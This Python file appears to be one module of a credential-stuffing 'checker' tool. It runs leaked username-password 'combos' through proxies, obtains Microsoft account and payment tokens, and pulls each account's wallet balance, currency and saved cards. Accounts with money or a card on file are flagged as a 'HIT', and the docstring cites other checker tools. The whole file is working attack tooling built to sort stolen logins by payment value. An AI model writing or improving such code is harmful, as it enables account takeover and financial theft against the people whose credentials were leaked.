"""Wallet balance + attached payment instruments.

Sources merged from Pluz (``paymentInstrumentsEx``) and Void (``ms_account.go``):
  * ``paymentinstruments.../paymentInstrumentsEx`` -> stored_value balance,
    cards on file (credit / debit)
A card on file with a zero wallet balance is still a HIT (same rule ThZ/Pluz
use).  The PIFD delegate token is required — a bearer token is refused.
"""
from __future__ import annotations

from typing import Optional

from ..models import Combo, Result, Status
from . import extract
from .account import fetch_payment
from .base import BaseModule, Ctx
from .ms_auth import get_account_token, get_token


class BalanceModule(BaseModule):
    name = "balance"
    label = "Balance / cards"
    description = "Wallet balance, currency and payment instruments"
    icon = "💰"
    aliases = ("bal", "wallet", "cards")

    def check(self, combo: Combo, ctx: Ctx, proxy: Optional[str] = None) -> Result:
        get_account_token(ctx, combo, proxy)  # raises on a dead session
        token = get_token(ctx, combo, proxy, "payment")
        if not token:
            return self.result(combo, Status.VALID, "login ok, payment token refused",
                               proxy or "")

        _tx, instr = fetch_payment(ctx, combo, proxy)
        parsed = extract.payment_instruments(instr)

        raw_balance = parsed["balance"]
        currency = parsed["currency"]
        cards = parsed["cards"]
        amount = extract.money(raw_balance)

        status = Status.HIT if (amount > 0 or cards) else Status.VALID
        detail = (f"{raw_balance} {currency}".strip() if raw_balance
                  else ("cards on file" if cards else "no balance"))
        return self.result(
            combo, status, detail, proxy or "",
            balance=raw_balance or None,
            currency=currency or None,
            cards=", ".join(cards) or None,
            card_count=len(cards) or None,
        )
